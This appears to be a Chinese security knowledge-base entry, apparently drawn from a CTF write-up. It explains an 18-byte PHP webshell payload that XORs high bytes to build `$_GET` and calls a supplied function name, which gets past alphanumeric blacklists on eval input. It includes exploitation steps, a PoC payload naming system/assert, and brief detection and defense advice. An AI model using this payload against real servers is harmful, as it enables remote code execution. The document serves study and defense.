---
id: web-php-rce-no-alnum-variable-variable-xor-short-webshell
title: 18 字节内、字母数字黑名单下的 PHP 短 webshell：`${高字节^0xff}{下标}()` 用 `${}` 可变变量 + `{}` 旧式下标直接调用函数
type: scenario
domain: web
path: web/php/rce
technique: no-alnum-variable-variable-xor-curly-offset-call
tags:
- php
- webshell
- no-alnum
- xor
- variable-variable
- waf-bypass
- length-limit
- php5
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:51:32+08:00'
  notes: 已对照原文与图 17/18 核对：18 字节 payload（URL 解码后含分号）与 %A0=get_the_flag 参数、高字节异或得 _GET（A0/B8/BA/AB 与 FF 异或）推导均一致；无 sources 字段；未实机复现。
url: /docs/web/php/rce/web-php-rce-no-alnum-variable-variable-xor-short-webshell/
draft: false
kb_aliases:
- 18 字节 无字母数字 webshell
- ${} 可变变量异或
- 无字母数字 ${}() 调用
- 短 payload 异或 webshell
- 高字节异或 _GET
---

## 一句话结论

提交的 PHP 代码被限制在 18 字节内且屏蔽 ASCII 字母、数字、下划线时，可用 URL 解码后的高字节异或拼出 `_GET`：`${%A0%B8%BA%AB^%ff%ff%ff%ff}{%A0}()` 解码后是 `${"\xA0\xB8\xBA\xAB" ^ "\xFF\xFF\xFF\xFF"}{0xA0}()`，异或得 `_GET` → `${_GET}` 即 `$_GET`，`{0xA0}` 为旧式花括号下标取 `$_GET[0xA0]`，末尾 `()` 把它当函数名调用；配合 `&%A0=get_the_flag` 参数，即可调用任一所给函数名。

## 原理

- **`${expr}` 可变变量语法**：`$$name` 是可变变量，`${expr}` 是其表达式形式——先对 `expr` 求值得到字符串，再把它当变量名取变量。`${"\xA0\xB8\xBA\xAB" ^ "\xFF\xFF\xFF\xFF"}` 按字节异或：`A0^FF=5F('_')`、`B8^FF=47('G')`、`BA^FF=45('E')`、`AB^FF=54('T')`，得到 `_GET` → `${...}` 求值为超全局变量 `$_GET`。
- **`{}` 旧式下标**：PHP 7.4 之前（弃用前）可用 `$_GET{0xA0}` 形式取数组/字符串下标（等价 `$_GET[0xA0]`），于是 URL 解码后的单字节可直接当键。
- **动态函数调用**：`$_GET[0xA0]()` 把参数值当函数名调用。请求中用参数名 `%A0`（解码后键就是字节 0xA0）传函数名（题目预置 `get_the_flag`，或 `assert`/`system`），其余 GET 参数传实参。
- **为什么能过过滤**：整段代码 URL 解码后仅 18 字节，只含 `$ { } ^ ( ) ;` 与 0xA0-0xFF 高字节，没有 ASCII 字母/数字/下划线；按 `[a-zA-Z0-9_]` 黑名单或“符号+高字节”白名单都拦不到。18 字节限制下，每字符 1 字节的高字节异或比值引号/`%XX` 字符串异或更短，故用 `^` 运算符直接写运算式。

## 触发条件

- 应用把用户提交的 PHP 代码 `eval()`/`assert()` 执行，并有“长度 ≤ 18 + 禁 ASCII 字母数字下划线”的黑名单（或只允许符号+高字节的白名单）。
- PHP 7.x 及以下（`${expr}` 可变变量、`{}` 下标在 PHP 7.x 可用；`{}` 下标 PHP 7.4 弃用、8.0 移除；`${}` 字符串插值 PHP 8.2 弃用）。
- 目标环境存在可调用的目标函数（题目预置函数，或 `assert`/`system` 等）。

## 利用步骤

1. 构造 18 字节代码：`${%A0%B8%BA%AB^%ff%ff%ff%ff}{%A0}();`（`%XX` 提交后 URL 解码为单字节）。
2. 参数名 `%A0`（解码后为 0xA0）传函数名，其余 GET 参数传实参：`...&%A0=get_the_flag`。
3. 服务端把解码后的 18 字节 `eval` 执行 → 等价 `$_GET["\xa0"]()`。

## PoC

```
# 提交的 code（URL 解码后 18 字节，无 ASCII 字母数字下划线）
${%A0%B8%BA%AB^%ff%ff%ff%ff}{%A0}();

# 携带的参数（参数名是单字节 0xA0）
&%A0=get_the_flag
```

等价明文（便于理解，实际会被过滤）：

```php
${"\xA0\xB8\xBA\xAB" ^ "\xFF\xFF\xFF\xFF"}{0xA0}();   // => $_GET[0xA0]();
```

原文实测该 payload 执行成功并拿到 flag。

## 变体与关联

- 同族其它写法：`~` 取反 + 反引号执行 [[web-php-rce-no-alnum-backtick-tilde-get-interpolation]]；异或拼字符串 + `$_($___[_])` 见 [[web-php-rce-no-alnum-xor-encoded-string-construction]]；`++` 自增构造变量函数 [[web-php-rce-no-alnum-self-increment-variable-function]]；位或/取反 [[web-php-rce-no-alnum-bitwise-or-string-construction]]、[[web-php-rce-no-alnum-bitwise-not-chinese-char]]。
- 若目标 PHP 8 没有 `{}` 下标，改用 `[...]` 下标或加长 payload。

## 检测与防御

- 检测：对 URL 解码后的提交内容检查是否含非 ASCII 高字节、`${`、以及“变量变量 + 括号调用”组合；eval 类入口对 `$ { } ^` 等符号敏感。
- 防御：不要把用户输入送进 eval/assert；不要用“长度限制 + 字符黑名单”当安全边界（黑名单必可绕）；升级 PHP 8 移除 `{}` 下标；白名单字符集 + 反解码后再审计。
